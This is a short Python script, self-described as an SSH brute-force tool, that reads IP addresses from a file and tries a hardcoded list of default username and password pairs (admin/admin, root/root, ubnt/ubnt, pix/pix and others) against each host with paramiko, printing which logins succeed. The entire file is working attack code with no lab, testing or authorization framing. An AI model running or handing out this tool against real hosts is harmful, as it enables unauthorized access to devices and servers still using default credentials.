import paramiko
import time
import sys
import os
import argparse

def read_ips(file_path):
    """Read IP addresses from the provided file."""
    if not os.path.exists(file_path):
        print(f"Error: File {file_path} not found.")
        sys.exit(1)
    with open(file_path, 'r') as file:
        return [line.strip() for line in file if line.strip()]

def try_ssh(ip, username, password):
    """Attempt to SSH into the target IP with given credentials."""
    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    
    try:
        ssh.connect(ip, username=username, password=password, timeout=5)
        print(f"Success: {ip} with {username}/{password}")
        ssh.close()
        return True
    except paramiko.AuthenticationException:
        print(f"Failed: {ip} with {username}/{password} - Authentication failed")
    except Exception as e:
        print(f"Failed: {ip} with {username}/{password} - Error: {str(e)}")
    finally:
        ssh.close()
    return False

def main():
    # Parse command-line arguments
    parser = argparse.ArgumentParser(description="SSH brute force script")
    parser.add_argument('ip_list', help="Path to the file containing IP addresses")
    args = parser.parse_args()
    
    # Define credentials to try
    credentials = [
        ('anonymous', ''),
        ('admin', 'admin'),
        ('admin', 'password'),
        ('root', 'root'),
        ('root', 'password'),
        ('ubnt', 'ubnt'),
        ('ubnt', 'password'),
        ('pix', 'pix'),
        ('pix', 'password')
    ]
    
    # Read IPs from file
    ip_list = read_ips(args.ip_list)
    
    # Try each IP with each credential pair
    for ip in ip_list:
        print(f"\nTrying IP: {ip}")
        for username, password in credentials:
            try_ssh(ip, username, password)
            time.sleep(1)  # Avoid overwhelming the target
    
if __name__ == "__main__":
    main()
